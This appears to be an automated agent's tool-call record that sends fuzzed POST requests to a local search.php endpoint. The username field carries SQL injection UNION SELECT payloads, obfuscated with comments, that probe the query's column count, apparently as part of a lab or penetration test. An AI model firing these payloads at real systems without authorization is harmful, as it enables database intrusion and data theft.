# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":4,"form":{"username":"{{params(p)}}"},"fuzztag":true,"max-requests":8,"method":"POST","url":"http://127.0.0.1:8080/search.php","variables":{"p":["x'/**/union/**/select/**/'AAAAA',2","x'/**/union/**/select/**/'AAAAA',2,3","x'/**/union/**/select/**/'AAAAA',2,3,4","x'/**/union/**/select/**/'AAAAA',2,3,4,5","x'/**/union/**/select/**/'AAAAA',2,3,4,5,6","x'/**/union/**/select/**/'AAAAA',2,3,4,5,6,7","%'/**/union/**/select/**/'AAAAA',2,3,4","x'/**/union/**/select/**/**/'AAAAA'"]}},"identifier":"union_literal_probe"}
```

